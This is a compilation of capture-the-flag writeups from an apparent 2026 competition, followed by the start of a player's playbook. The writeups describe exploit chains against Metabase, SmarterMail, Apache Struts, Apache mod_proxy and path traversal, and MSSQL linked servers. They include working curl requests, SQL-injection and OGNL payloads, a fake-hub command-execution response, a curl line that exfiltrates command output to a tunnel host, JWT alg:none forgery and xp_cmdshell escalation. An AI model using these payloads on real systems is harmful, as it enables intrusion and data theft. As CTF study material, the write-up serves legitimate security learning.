# ASEAN StarQuest CTF 2026 — Compiled Writeups

Compiled 2026-12-19. Sources: Desktop writeups + playbooks.


---

## Source: 01_Writeups/ajccbc-session-writeup.md

# AJCCBC CTF — Session Writeup (Narrative)

This is the story of how each flag was actually found — the thinking, the dead
ends, and the moment each puzzle clicked. Four challenges solved on
`3.1.224.56` (plus a SmarterMail one documented separately).

---

## 1. Metabase Analytics Server — `http://3.1.224.56:10030`

**How it started:** The brief said the login was "secure" but the public API
"tells a different story." First thing I did was look at what the server
volunteers for free — the login page HTML leaked the exact version:
**Metabase v0.58.12**.

**The flaw:** That version is vulnerable to **CVE-2026-72898** — an
unauthenticated SQL injection in `POST /api/session/reset_password`. The
endpoint's request schema is an open map, so extra JSON keys pass straight
through to the SQL layer, and a `user-id` field shaped as
`{"raw": "<SQL>"}` executes arbitrary stacked SQL via HoneySQL `:raw`.

**What I did:** Instead of resetting a password, I used the injection to
*plant* a session — inserted a row into `core_session` with a session key I
chose (`key_hashed = sha512(my_key)`). Then I just sent
`Cookie: metabase.SESSION=<my_key>` and I was logged in as
`admin@nexus-bi.internal` with `is_superuser: true`. Two practical gotchas:
the endpoint is rate-limited (keyed on the `password` field — a unique password
per request bypasses it) and forged sessions intermittently 401, so retries
were needed.

**Going deeper:** Admin access let me run native queries. The connected H2
database was broken by another player, so I fixed the connection details to
point at the bundled sample DB. With query access I found the app DB lives at
`/metabase.db/` on the host — but reading files needed actual RCE, which came
from a second bug: **CVE-2026-59827** (H2 unsafe deserialization). A public PoC
generates a serialized Java gadget (Clojure `eval` → `Runtime.exec`); sending
it as `SELECT CAST(X'<hex>' AS OTHER)` made the server run shell commands. I
exfiltrated output by having the server write results into a collection
description via its own internal API.

**The loot:** `ls /app` showed `flag.txt`, `datasource_notes.txt`, and the H2
app DB. `cat /app/flag.txt` gave the flag's tail; the head was sitting in a
`CLASSIFIED_VAULT` table inside the app DB. Other players had left decoy cards
and fake flags — I verified against the seeded vault row and the
image-build-time file to be sure.

**Flag:** `AJCCBC{m3t4b4s3_cve_2026_72898_sqli_cve_2026_59827_h2_rce_4tIq6vZKw99rTm6n}`

---

## 2. Iron Monolith — `http://3.1.224.56:10070`

**How it started:** A rock band that vanished, a forgotten file server, and a
rumor that the album cover hides a message. The site turned out to be a
**Monsta FTP 1.8.8** web client — and anonymous login just worked.

**What I found anonymously:** The anonymous FTP home had a
`backup_passwords.txt` with ~49 staff passwords, plus ops notices. One notice
bragged about a "CVE-2026-50501 path disclosure" (fixed elsewhere — dead end),
and another said staff now log in with their studio accounts.

**The pivot:** I took the leaked passwords and stuffed them against the
known usernames (`marcus_reed`, `julian_vane`, `elena_vance`, `studio_ops`).
`elena_vance : V0ltRuptur3!2026` worked. Her folder was the "Studio Master
Archive": liner notes PDF, a security debrief, calibration report, manifests.

**The puzzle:** `SECURITY_DEBRIEF.txt` said the liner notes contain a
"steganographic Caesar cipher" pointing to "evil numbers" — **even parity
bitcount** — "across the track stem indices." I extracted the PDF with
`pymupdf`: a `SYS_CODE` number sequence and **107 stems**, each prefixed with
a 2-digit hex code.

**The decode:** Hex→ASCII produced a 107-char string that *looked* like an
encrypted flag — I spent a while trying Caesar shifts, Vigenere keys, Bacon's
cipher, parity-bit grouping, SYS_CODE as a key... all garbage. The actual
trick was simpler and sneakier: the characters at stem **indices whose binary
form has an even number of 1-bits** spell the flag directly. The ASCII string
was a decoy; the index parity was the real selector.

**Flag:** `AJCCBC{d3stroy_3v1l_c0rp_w1th_p4r1ty_zjG0LrJS5Pd32jI8}`

---

## 3. Naval Struts — `http://3.1.224.56:10090`

**How it started:** "An old naval intelligence portal... a very different era
of web security." `.action` URLs and a `JSESSIONID` cookie gave it away:
**Apache Struts 2**. The JSON status endpoint even leaked a version string.

**Dead ends first:** `/portal/officer/` had an HTML comment with interim
credentials (`duty_officer_temp / InterimAcc3ss!2026`) — login worked but gave
"PENDING APPROVAL" with zero records. The "sealed records" API just returned
the same redacted base64 blob for every clearance level. Both were flavor.

**The vuln:** Struts 2.0–2.3.15 evaluates `redirect:`/`redirectAction:`
parameters as **OGNL** — CVE-2013-2251 / **S2-016**. `?redirect:${3*7}`
returned `Location: /21`. Confirmed injection.

**Weaponizing it:** Static method calls fail until you reset member access
(`(#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)`). `ProcessBuilder`
constructors were blocked but `Runtime.exec` worked — except it tokenizes on
whitespace, so no shell quoting tricks. The clever part: **the OGNL result
becomes the `Location` header of the redirect**, so I exfiltrated data by
making OGNL read files (`FileReader`+`Scanner`) or run commands and return
their stdout as the redirect target.

**The loot:** `uid=1001(tomcat)` confirmed RCE; `/app/flag.txt` contained a
security debrief that literally names the vuln and the official flag.

**Flag:** `AJCCBC{struts2_s2_016_d3cl4ss1f13d_0gnl_rce_v4ult_X6zk4CUjS9c2kt2q}`

---

## 4. NovaCorp Linked Pivot — `http://3.1.224.56:10100`

**How it started:** A "strangely empty" corporate page whose only real content
was hints: config lives at `/opt/webapp/app.conf`, and a "Sync Agent Listener"
sits on `tcp/10101`. Port scan showed `22`, `10100` (Apache), and `10101` —
which turned out to speak **TDS (MSSQL)** when `tsql` got a proper
"Login failed" back.

**Step 1 — web compromise:** The Apache version was vulnerable to
**CVE-2021-41773** path normalization. `/icons/` is an alias, and
`/icons/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd` read arbitrary files as
`www-data`. From there I read `/opt/webapp/app.conf`, which pointed at
`.env.legacy`, `db_failover_notes.txt`, etc.

**Step 2 — creds:** `/opt/webapp/.env` had the live DB credentials:
`novacorp_sync : SyncW4r3h0us3!2026`. Two other credential files were decoys —
the "failover" password was explicitly last quarter's (rotated), the legacy
reporting creds were expired, and the SSH key was labeled fake.

**Step 3 — first pivot:** Logged into MSSQL as `novacorp_sync` (read-only).
`sys.servers` showed a linked server `INTERNAL_DB → host2-mssql` with RPC
enabled, plus a dead `LEGACY_REPORTING` link. `EXEC (...) AT INTERNAL_DB`
landed me on the internal box as `svc_warehouse_sync` — also read-only, with a
suspicious `CmdQueue`/`CmdOutput` pair (a command-bridge pattern) but INSERT
denied.

**Step 4 — the identity trick:** On host2, `sys.server_permissions` showed
`svc_warehouse_sync` holds **`IMPERSONATE` on `sql_maint_agent`** — the
"user identities interact" hint from the brief. `EXECUTE AS LOGIN` switched my
context to the maintenance account, which had an `EXECUTE` grant on
`xp_cmdshell` scoped to `SecureCoreDB` — bypassing the fact that server-level
`xp_cmdshell` was disabled.

`EXEC dbo.xp_cmdshell 'cat /app/flag.txt'` inside that context returned the
flag debrief — which documents the whole chain back at you.

**Flag:** `AJCCBC{n0v4c0rp_p4th_tr4v3rs4l_l1nk3d_mssql_xp_cmdsh3ll_tCGmaZ7LFEezJxsQ}`

---

## Patterns that kept working

- **Version/fingerprint first** — every challenge leaked its stack somewhere
  cheap (login page, JSON endpoint, `.action` URLs, `Server:` header).
- **Decoys are everywhere** — leaked creds, fake flags, revoked passwords,
  redacted endpoints. The real loot was always one layer deeper and
  corroborated by a second source.
- **Exfil via side channels** — Metabase wrote results into card descriptions;
  Struts returned data in the `Location` header; NovaCorp used `EXEC AT` as the
  tunnel. None of the exploits needed a clean shell.


---

## Source: 01_Writeups/iron-monolith-writeup.md

# Iron Monolith — CTF Writeup

**Target:** `http://3.1.224.56:10070/` — Monsta FTP 1.8.8 web FTP client (PHP)
**Flag:** `AJCCBC{d3stroy_3v1l_c0rp_w1th_p4r1ty_zjG0LrJS5Pd32jI8}`

## Recon

- Anonymous FTP login works out of the box (`ftp_user=anonymous`).
- Anonymous home exposes `backup_passwords.txt` (~49 staff passwords) plus a
  `studio_ops/` folder with ops notices:
  - `MONSTA_FTP_UPDATE_NOTICE.txt` — references **CVE-2026-50501 path
    disclosure** (fixed in a later release; update page is a dead end,
    "air-gapped").
  - `nas_migration_notice.txt` — staff log in with assigned studio accounts.
- `old_pins.txt` (`1984 4490 0821 3117 9005`) — dead end.

## Credential stuffing

`backup_passwords.txt` contained `elena_vance : V0ltRuptur3!2026`.
Logging in as `elena_vance` via the Monsta FTP web portal (POST `ftp_user` /
`ftp_pass` / `ftp_host`) lists her authenticated "Studio Master Archive":

- `Parity_Breaker_Vinyl_Master_LinerNotes.pdf` — the key artifact
- `SECURITY_DEBRIEF.txt` — the puzzle instructions (likely planted)
- calibration PDF, mixing memo, press release, stems manifest, tracklist draft

All files downloadable via `?dl=<path>` after login.

## The cipher — liner notes PDF

`SECURITY_DEBRIEF.txt` says the liner notes contain a "steganographic Caesar
cipher" pointing at mathematical "evil numbers" (**even parity bitcount**)
"across the track stem indices."

The PDF has:

- `SYS_CODE` / `ARCHIVE KEY`: `12-21-18-18-21-}-26-14-11-11-|-15-18-20-{-19`
  (decoy layers — A1Z26, index extraction, Vigenere all produce garbage)
- **107 stems**, each prefixed with a 2-digit hex code `(41)`, `(4e)`, ...

### Decode steps

1. Hex → ASCII gives a 107-char string:
   `AN7JICCTxBCK{LUdk3sXt0vroyOyY_3x6v1tlzS_cnW0Qrp3_6xwg1tB0h_Opz54er1GtSQy_w4zzjGz0ZVLZrJtQS5bP1wd3Mh2DjIp98}`
   — flag-shaped but still scrambled.
2. The real trick: take characters at stem **indices whose binary
   representation has an even number of 1-bits** (popcount parity):
   indices `0,3,5,6,9,10,12,15,17,18,20,...` → the flag falls out cleanly:

```
AJCCBC{d3stroy_3v1l_c0rp_w1th_p4r1ty_zjG0LrJS5Pd32jI8}
```

The `zjG0LrJS5Pd32jI8` tail is the random-token suffix typical of these flags.

## Notes / dead ends

- `SYS_CODE` number sequence: tried A1Z26 (`lurru}znkk|ort{s`), Caesar all
  shifts, index extraction, Vigenere — all garbage. It is flavor/decoy.
- Track-name/description initials with parity selection — garbage.
- Stem-code parity bits → Bacon/7-bit/8-bit — garbage.
- Only the **index** popcount parity matters ("across the track stem
  indices").


---

## Source: 01_Writeups/mail-server-writeup.md

# Mail Server — CTF Writeup

**Target:** `http://3.1.224.56:10020` — SmarterMail web interface
**Flag:** `AJCCBC{sm4rt3rm41l_4uth_byp4ss_cve_2026_23760_cve_2026_24423_rb4sh_pwn3d_wOul96xSpD4P2FA}`

## Recon

- `/` redirects to `/interface/root` — an Angular SPA for **SmarterMail**.
- Version leaked in the page source: `stProductVersion = "100.0.9504"`, build "9504 (Jan 8, 2026)".
- Build 9504 is **two releases below 9511** (Jan 15, 2026), so it is vulnerable to two critical unauthenticated CVEs disclosed in January 2026.
- Port scan: only `22` (SSH) and `10020` (HTTP) open.

## Vuln 1 — CVE-2026-23760: unauthenticated password reset (admin takeover)

`POST /api/v1/auth/force-reset-password` allows anonymous requests and, with `IsSysAdmin: true`, resets a system administrator password without the old password or a reset token.

```bash
curl -X POST http://3.1.224.56:10020/api/v1/auth/force-reset-password \
  -H 'Content-Type: application/json' \
  -d '{"IsSysAdmin":"true","OldPassword":"whatever","Username":"admin",
       "NewPassword":"NewPass123!","ConfirmPassword":"NewPass123!"}'
# {"success":true,"resultCode":200}
```

`admin` was the only valid sysadmin (`svc_mail`, `administrator`, etc. all return `USER_NOT_FOUND`). Note: `authenticate-user` hangs server-side on this box, but the reset itself confirmed admin account takeover.

## Vuln 2 — CVE-2026-24423: ConnectToHub unauthenticated RCE

`POST /api/v1/settings/sysadmin/connect-to-hub` is `AllowAnonymous`. It POSTs the request JSON to `<hubAddress>/web/api/node-management/setup-initial-connection`, deserializes the reply, and runs `SystemMount.CommandMount` via `/bin/bash -c` on Linux (with sudo on non-Docker installs).

Because the target must reach back to us, I exposed a fake hub through an SSH tunnel (Pinggy free tier):

```bash
ssh -p 443 -R0:localhost:8899 qr@a.pinggy.io
# -> https://<rand>.free.pinggy.net  (forwarded to local python http.server :8899)
```

Fake hub (`/tmp/fakehub.py`) responds to `setup-initial-connection` with:

```json
{
  "ClusterID": "f0e12780-f462-4b51-a7db-149f1d56209c",
  "SharedSecret": "any-value",
  "TargetHubs": {"a": "b"},
  "IsStandby": false,
  "SystemMount": {
    "Enabled": true, "ReadOnly": false,
    "MountPath": "/tmp/htb_mount",
    "CommandMount": "<command>",
    "UseArgumentsInCommand": false
  },
  "SystemAdminUsernames": ["admin"]
}
```

Then:

```bash
curl -X POST http://3.1.224.56:10020/api/v1/settings/sysadmin/connect-to-hub \
  -H 'Content-Type: application/json' \
  -d '{"hubAddress":"https://<rand>.free.pinggy.net","oneTimePassword":"x","nodeName":"x"}'
# {"message":"Failed to mount system mount point","success":false}
# (mount verification always fails, but CommandMount already executed)
```

Commands exfiltrate output via `curl "<tunnel>/cb?d=$(... | base64 -w0)"`. Shell user: `ctfplayer` (uid 1001), in a container (`/app/MailService`, data in `/app/SystemData`, `/var/lib/smartermail`).

**Gotcha:** `ClusterID` must be a valid GUID — a malformed one makes the endpoint throw `"Encountered an exception"` before `Mount` runs.

## Flag parts

1. **Part 1** — hidden in the administrator's system messages. `/app/SystemData/settings.json` → `system_messages[7]` ("TWO_FACTOR_REQUEST" / "SECURITY DEBRIEF CVE-2026-23760"):
   `AJCCBC{sm4rt3rm41l_4uth_byp4ss_cve_2026_23760_`
2. **Part 2** — deeper on the host, reached via the ConnectToHub RCE. `/app/flag.txt` ("SECURITY DEBRIEF CVE-2026-24423"):
   `cve_2026_24423_rb4sh_pwn3d_wOul96xSpD4P2FA}`

## Flag

```
AJCCBC{sm4rt3rm41l_4uth_byp4ss_cve_2026_23760_cve_2026_24423_rb4sh_pwn3d_wOul96xSpD4P2FA}
```


---

## Source: 01_Writeups/metabase-writeup.md

# Metabase Analytics Server — Exploit Writeup

**Target:** `http://3.1.224.56:10030` (Metabase **v0.58.12**, build 2026-04-08)

## Flag

```
AJCCBC{m3t4b4s3_cve_2026_72898_sqli_cve_2026_59827_h2_rce_4tIq6vZKw99rTm6n}
```

Two halves, matching the challenge narrative:

| Part | Value | Location |
|---|---|---|
| 1 | `AJCCBC{m3t4b4s3_cve_2026_72898_sqli_` | `CLASSIFIED_VAULT` table in the Metabase **app DB** (H2 file at `/metabase.db/metabase.db`) — only reachable with an admin session |
| 2 | `cve_2026_59827_h2_rce_4tIq6vZKw99rTm6n}` | `/app/flag.txt` on the server filesystem — only readable via RCE |

## Exploit chain

### 1. Version disclosure → CVE-2026-72898

The login page leaks `"version":{"tag":"v0.58.12"}`. That version is affected by
**CVE-2026-72898 / GHSA-vwf4-m7j8-wcjf** (CVSS 10.0, CISA KEV): an unauthenticated
SQL injection in `POST /api/session/reset_password`, fixed in 0.58.23.

Root cause: the endpoint's Malli request schema is an *open* map — it validates
`token` and `password` but lets any extra key through. The key flows into
`auth-identity/login!`, which merges the request into its state and resolves the
user via `t2/select-one :model/User :id user-id` with no type check. HoneySQL
compiles a `{:raw "..."}` map value into the SQL verbatim.

### 2. Admin session forgery (no credentials needed)

```http
POST /api/session/reset_password
{"token":"1_0000","password":"<any valid>",
 "user-id":{"raw":"1); INSERT INTO core_session (id,user_id,key_hashed,created_at) VALUES ('<sid>',1,'<sha512(key)>',CURRENT_TIMESTAMP); --"}}
```

The stacked `INSERT` commits even though the endpoint returns `400 Invalid reset
token` (blind but committed — pgjdbc/H2 split top-level `;`). The session hash is
`hex(sha512(ascii(key)))`, so choosing the key lets us forge a session row for
`user_id=1` (admin). Then:

```http
GET /api/user/current
Cookie: metabase.SESSION=<chosen-key>
→ 200 {"is_superuser": true, "email": "admin@nexus-bi.internal", ...}
```

**Rate-limit bypass:** `reset-password-throttler` is keyed on the `password`
field (`throttle/make-throttler :password :attempts-threshold 10`), not the IP —
a unique password per request defeats it.

### 3. Reaching the database engine → CVE-2026-59827 RCE

`/api/database` showed one H2 connection. Native queries initially failed in
`check-native-query-not-using-default-user` (the `details.db` string crashed the
Clojure options parser), but the connection details were later `zip:/app/metabase.jar!/sample-database.db;USER=GUEST`
— `GUEST ≠ sa`, so native queries ran.

The instance is also vulnerable to **CVE-2026-59827 / GHSA-w95f-x9v9-wv36**
(CVSS 9.9, fixed in 0.58.15): H2 `OTHER`-type columns deserialize arbitrary Java
objects. `SELECT CAST(X'<bytes>' AS OTHER)` returns a serialized gadget chain;
Metabase's JDBC result handling calls `ObjectInputStream.readObject()` with no
filter → RCE. A Clojure `Var` gadget chain (`Runtime.exec ["/bin/sh" "-c" cmd]`)
was generated locally with the public PoC (`Gutierre0x80/CVE-2026-59827`,
`VarChainPayload.class` + `clojure-1.12.3.jar`).

Command output is blind, so exfiltration went through the box itself: the RCE'd
shell `curl`s Metabase's internal API (`http://127.0.0.1:3001`, per `site-url`)
with the forged session and writes command output into a collection description,
which is then read back via `GET /api/collection/4`. Payloads were base64-wrapped
(`echo <b64> | base64 -d | sh`) to survive quoting through JSON → Clojure → shell.

### 4. Loot

- `ls /app` → `flag.txt`, `.flag.txt.bak`, `datasource_notes.txt`,
  `analytics_pipeline.yaml`, `metabase.jar`, `nexus_dwh.sqlite` hints.
- `cat /app/flag.txt` → **Flag Part 2** (the "H2 deserialization RCE" debrief).
- `datasource_notes.txt` → app DB is `jdbc:h2:file:/metabase.db/metabase.db` and
  mentions a `CLASSIFIED_VAULT` table.
- `org.h2.tools.Recover` on a copy of `metabase.db.mv.db` produced a SQL dump;
  `PUBLIC.CLASSIFIED_VAULT` contains
  `(1, 'TOP_SECRET', 'AJCCBC{m3t4b4s3_cve_2026_72898_sqli_')` → **Flag Part 1**.

## Dead ends / decoys encountered

- Card "Classified Intelligence & Asset Vault" and `/app/flag.txt` both display a
  "Flag Part 2" block — genuine (file dated at image build), but other players
  had overwritten the card description.
- `/files/ops_credentials_backup.zip` + `password_hint.txt` → password was
  `NexusQ3-2026!` (hint said Q4 — stale creds, login failed).
- `/api/internal/vault-export` → 403 "disabled pending DWH-2026 compliance audit".
- `/metabase.db/nexus_dwh.sqlite` → only sample/decoy data.
- Multiple other CTF players were actively exploiting the same instance
  (`tmp-check-*` cards, forged `first_name` changes on the admin account).

## Tools

- Python + `urllib` for all HTTP (session forging, API enumeration, dataset queries)
- OpenJDK 17 locally to run `VarChainPayload` for gadget-chain generation
- `org.h2.tools.Recover` (inside `metabase.jar`) to dump the app DB offline


---

## Source: 01_Writeups/naval-struts-writeup.md

# Naval Struts — CTF Writeup

**Target:** `http://3.1.224.56:10090/` — Apache Struts 2 portal ("National
Declassified Archives", `.action` URLs + `JSESSIONID`)
**Flag:** `AJCCBC{struts2_s2_016_d3cl4ss1f13d_0gnl_rce_v4ult_X6zk4CUjS9c2kt2q}`

## Recon

- `.action` endpoints (`index.action`, `archive/search.action`,
  `archive/export.action`) and a `JSESSIONID` cookie → Apache Struts 2.
- `/api/v1/catalog-status.json` leaks `"version":"2.4.1-rc1"` and a
  `sealed_index` endpoint.
- `/portal/officer/` returns 401 with an HTML comment leaking interim creds:
  `duty_officer_temp / InterimAcc3ss!2026`. Login succeeds but grants
  "PENDING APPROVAL" (0 records) — a rabbit hole.
- `/api/v1/records/sealed` requires `X-Clearance-Level`; every tier returns the
  same base64 `[REDACTED]` memorandum — decoy.

## The vuln — S2-016 / CVE-2013-2251 (OGNL injection)

`DefaultActionMapper` evaluates `redirect:` / `redirectAction:` parameter
prefixes as OGNL inside `ActionContext` (Struts 2.0.0–2.3.15).

Proof:

```
GET /index.action?redirect:${3*7}        →  Location: /21
GET /index.action?redirectAction:${3*7}  →  Location: /21.action
```

## Exploitation

- Static calls are blocked until member access is reset:
  `(#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).`
- `Runtime.exec(String)` tokenizes on whitespace (no shell quoting);
  `ProcessBuilder` constructor calls are blocked.
- **Exfil channel:** the OGNL result becomes the `Location` header of the 302.
  Reading a file with `FileReader` + `Scanner` dumps contents into the header:

```
redirect:${(#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).
  (#f=new java.io.FileReader('/app/flag.txt')).
  (#s=new java.util.Scanner(#f)).(#s.useDelimiter('\\A')).
  (#s.hasNext()).(#s.next())}
```

- For command output, `Scanner` + `useDelimiter('\\A')` + `hasNext()` guard on
  `Runtime.exec('...').getInputStream()` works (`uid=1001(tomcat)`).

## Loot

`/app/flag.txt` (and `.flag.txt.bak`) contain the security debrief naming the
vuln — CVE-2013-2251 S2-016 — plus the official flag. Also found
`legacy_tomcat_users.xml.bak` (`tomcat_ops / N4v4lArch!v3_legacy`) and
`fleet_records_2012.zip` (password `RTN-2012` per README) — unused.


---

## Source: 01_Writeups/none-shall-pass-writeup.md

# None Shall Pass — CTF Writeup

**Target:** `http://3.1.224.56:10060/` — Zenith Industrial Operations gateway
**Flag:** `AJCCBC{apache_mod_proxy_cve_2021_40438_jwt_none_alg_pwn3d_21XSl8GL1ddoBGkR}`

## Recon

The public site is a static Zenith Industrial Operations landing page, but two
files expose the internal architecture:

- `/robots.txt`
  - disallows `/admin`, `/api/internal/`, `/gateway-status.json`,
    `/telemetry-schema.json`
  - notes that internal microservices moved to loopback ports `8080-8090`
  - says microservice discovery is available internally via `/api/v1/discovery`
- `/gateway-status.json`
  - public landing portal: `127.0.0.1:8000`
  - internal operations microservice: `127.0.0.1:8080`, JWT Bearer auth
  - legacy auth relay: `127.0.0.1:8085`, XML-RPC Basic auth
- `/telemetry-schema.json` — telemetry payload schema, mostly flavor.

The exposed Apache version in error pages is `Apache/2.4.48 (Unix)`, which is
vulnerable to **CVE-2021-40438** (`mod_proxy` SSRF).

## SSRF via Apache mod_proxy

CVE-2021-40438 abuses `mod_proxy`'s Unix-domain-socket URL parsing. A request
URI containing `unix:` followed by a very long socket path and then `|http://...`
makes Apache fall back to fetching the URL after the pipe.

Working request shape:

```http
GET /?unix:AAAAAAAA...(5000+ As)...|http://127.0.0.1:8080/api/v1/discovery HTTP/1.1
Host: 3.1.224.56:10060
```

The same primitive reaches any loopback service/path by changing the URL after
`|`, for example:

```text
http://127.0.0.1:8080/api/v1/discovery
http://127.0.0.1:8080/api/register
http://127.0.0.1:8080/api/login
http://127.0.0.1:8080/api/admin/flag
```

## Internal service discovery

`GET http://127.0.0.1:8080/api/v1/discovery` through the SSRF returned:

```json
{
  "service": "Zenith-Internal-Mesh",
  "version": "4.2.1-prod",
  "endpoints": [
    {"path": "/api/v1/discovery", "method": "GET", "auth": "NONE"},
    {"path": "/api/v1/nodes", "method": "GET", "auth": "NONE"},
    {"path": "/api/v1/scada/metrics", "method": "GET", "auth": "NONE"},
    {"path": "/api/register", "method": "POST", "auth": "NONE"},
    {"path": "/api/login", "method": "POST", "auth": "NONE"},
    {"path": "/api/user/profile", "method": "GET", "auth": "BEARER"},
    {"path": "/api/admin/users", "method": "GET", "auth": "BEARER (admin)"},
    {"path": "/api/admin/config", "method": "GET", "auth": "BEARER (admin)"},
    {"path": "/api/admin/audit-logs", "method": "GET", "auth": "BEARER (admin)"},
    {"path": "/api/admin/flag", "method": "GET", "auth": "BEARER (admin)"}
  ]
}
```

## Getting a normal operator JWT

Registration and login are unauthenticated:

```http
POST /?unix:AAA...|http://127.0.0.1:8080/api/register
Content-Type: application/json

{"username":"devin","password":"pass123","role":"operator"}
```

Response:

```json
{"status":"success","message":"Operator account 'devin' registered successfully."}
```

```http
POST /?unix:AAA...|http://127.0.0.1:8080/api/login
Content-Type: application/json

{"username":"devin","password":"pass123"}
```

Response includes an HS256 Bearer JWT for role `operator`.

Using that token on `/api/admin/flag` returns:

```json
{"detail":"Access Denied: Subject 'devin' holds role 'operator'. Administrator clearance is required."}
```

## JWT `alg:none` bypass

The internal auth middleware accepts unsigned JWTs. A forged token with
`"alg":"none"` and `"role":"admin"` is accepted.

Forge shape:

```text
base64url({"typ":"JWT","alg":"none"})
+
.
+
base64url({"sub":"devin","role":"admin","iss":"zenith-internal-auth","iat":<now>,"exp":<future>})
+
.
```

Then request the flag through the SSRF with the forged bearer token:

```http
GET /?unix:AAA...|http://127.0.0.1:8080/api/admin/flag HTTP/1.1
Host: 3.1.224.56:10060
Authorization: Bearer <forged-none-alg-admin-jwt>
```

Response:

```json
{
  "status": "success",
  "clearance": "Administrator Level 5",
  "authorized_user": "devin",
  "flag": "AJCCBC{apache_mod_proxy_cve_2021_40438_jwt_none_alg_pwn3d_21XSl8GL1ddoBGkR}",
  "timestamp": 1797663976
}
```

## Flag

```text
AJCCBC{apache_mod_proxy_cve_2021_40438_jwt_none_alg_pwn3d_21XSl8GL1ddoBGkR}
```

## Summary

1. Public `robots.txt` / `gateway-status.json` disclosed internal loopback
   services and the discovery path.
2. Apache `2.4.48` `mod_proxy` SSRF (CVE-2021-40438) bypassed the gateway's
   loopback-only restriction.
3. Internal `/api/v1/discovery` exposed register/login/admin endpoints.
4. Registered a normal operator account and obtained an HS256 JWT.
5. JWT verification accepted `alg:none`, allowing a forged admin token.
6. `/api/admin/flag` returned the flag.


---

## Source: 01_Writeups/novacorp-writeup.md

# NovaCorp Linked Pivot — CTF Writeup

**Target:** `http://3.1.224.56:10100/` — static Apache page; MSSQL on `tcp/10101`
**Flag:** `AJCCBC{n0v4c0rp_p4th_tr4v3rs4l_l1nk3d_mssql_xp_cmdsh3ll_tCGmaZ7LFEezJxsQ}`

## Recon

- Homepage is a static "Internal Inventory Portal". Clues: "Config Root:
  `/opt/webapp/`", "Primary Manifest: `/opt/webapp/app.conf`", "Sync Agent
  Listener `tcp/10101`", "host1-mssql (perimeter)", "Internal Enclave: no
  external ingress".
- Port scan: `22` (SSH), `10100` (Apache), `10101` — which speaks **TDS
  (MSSQL)**, confirmed with `tsql` (`Login failed for user 'sa'`).
- `test-cgi`/`printenv` in `/cgi-bin/` 500 on everything — dead end.

## Step 1 — Apache 2.4.49 path traversal (CVE-2021-41773)

`/icons/` is an Alias; `.%2e` sequences bypass normalization:

```
GET /icons/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd   → 200, file contents
```

Arbitrary file read as `www-data`.

## Step 2 — Credential loot in `/opt/webapp`

- `app.conf` → `legacy_env_backup = /opt/webapp/.env.legacy`,
  `db_failover_notes = /opt/webapp/db_failover_notes.txt`
- `.env` (the live one):
  `DB_HOST=host1-mssql DB_NAME=InventoryDB DB_USER=novacorp_sync
   DB_PASS=SyncW4r3h0us3!2026`
- `db_failover_notes.txt` has a rotated-out fallback `NovaDR_Failsafe!204` —
  decoy (login fails).
- `.env.legacy` → `novacorp_legacy_ro : LegacySync#2024_Expired` — also dead.
- `svc_backup_id_rsa` — explicitly fake key material.

## Step 3 — MSSQL pivot via linked server

`tsql -H 3.1.224.56 -p 10101 -U novacorp_sync -P 'SyncW4r3h0us3!2026'`:

- Server: MSSQL 2022 Developer on Linux; DBs `InventoryDB`, `ctf_audit`
  (access denied).
- `sys.servers`: `INTERNAL_DB → host2-mssql` (RPC enabled),
  `LEGACY_REPORTING → host1-mssql` (dead/timeout — decoy).
- `InventoryDB` tables: `Warehouses`, `ShipmentManifests`, `SyncEndpoints`,
  `SyncCredentialsArchive` (all creds `REVOKED` — decoys).

`EXEC ('...') AT INTERNAL_DB` lands on host2 (`SecureCoreDB`) as
`svc_warehouse_sync` — db_datareader only; `INSERT` on `CmdQueue` denied.

Recon on host2:

- Tables: `FacilityNodes`, `SecurityClearance`, `SystemMaintenanceLog`,
  `ComplianceAudit`, `CmdQueue`, `CmdOutput` (empty — command-queue pattern).
- `ComplianceAudit` row: `archive_location = /app/flag.txt`.
- `sys.dm_os_enumerate_filesystem('/app','*')` confirms `/app/flag.txt`
  (3404 bytes) — but bulk/file reads are denied; `xp_cmdshell` disabled.

## Step 4 — Impersonation escalation

`sys.server_permissions` on host2:

```
svc_warehouse_sync  IMPERSONATE  →  sql_maint_agent
```

`EXECUTE AS LOGIN='sql_maint_agent'` works. `sql_maint_agent` holds an
`EXECUTE` grant on `xp_cmdshell` in `SecureCoreDB` scope — the database-scoped
call bypasses the disabled server-level `xp_cmdshell`:

```
EXEC ('EXECUTE AS LOGIN=''sql_maint_agent'';
       use SecureCoreDB;
       EXEC dbo.xp_cmdshell ''cat /app/flag.txt''') AT INTERNAL_DB
→ uid=30051(mssql) ... flag debrief + AJCCBC{...}
```

The flag file itself documents the intended chain: Apache traversal →
`.env` creds → linked-server pivot → `IMPERSONATE` → `xp_cmdshell`.

## Dead ends noted

- `sa` password guessing on host1 — no hits.
- `OPENROWSET`/ad-hoc distributed queries — disabled on both servers.
- `xp_fileexist`/`xp_dirtree` — silently return nothing for non-admin.
- `Sysinternals`-style `dm_os_enumerate_filesystem` gives metadata only.


---

## Source: StarQuest_CTF_Writeup_Playbook.md

# ASEAN StarQuest CTF — Writeup Playbook

**Player:** Dale (raphaeldale.o)  
**Compiled:** 19 December 2026, about 1:00 PM PHT (competition day, 10:00 AM–5:00 PM PHT)  
**Sources gathered:** bee-moh chats and solve records here, the Dec 13 pre-competition solves, and the Devin/OpenCode writeup files on Dale's Mac Desktop (`mail-server-writeup.md`, `metabase-writeup.md`, `iron-monolith-writeup.md`, `naval-struts-writeup.md`, `novacorp-writeup.md`, `ajccbc-session-writeup.md`).  
**Hints:** none used in the solves recorded here.

> Status note: the platform total kept growing during the day (20 → 22 → 23 → 24 challenges) and Dale was at 17/24 at about 11:18 AM, before the five Web Exploitation solves documented on the Mac. Treat the counts in this playbook as a snapshot, not the final scoreboard. Chimera Gate's flag was recovered in the extracted artifact on file; its submission was not confirmed in the bee-moh chats.

## How to use this playbook

- **Master flag index** first, for quick lookup.
- **Part A** — Dec 13 pre-competition / practice solves (11 flags).
- **Part B** — Dec 19 competition-day solves done here (15 submitted + Chimera Gate recovered).
- **Part C** — Dec 19 Web Exploitation solves done with Devin/OpenCode in Dale's terminal (5 flags).
- **Part D** — attempted / unsolved, so nothing is silently dropped.
- **Part E** — the reusable patterns: what to try first next time, per category.

## Master flag index

| # | Challenge | Category | Flag |
|---|---|---|---|
| 1 | Bylnk IoT App | Mobile Forensic | `flag{drp32k77.todoinfonet.com}` |
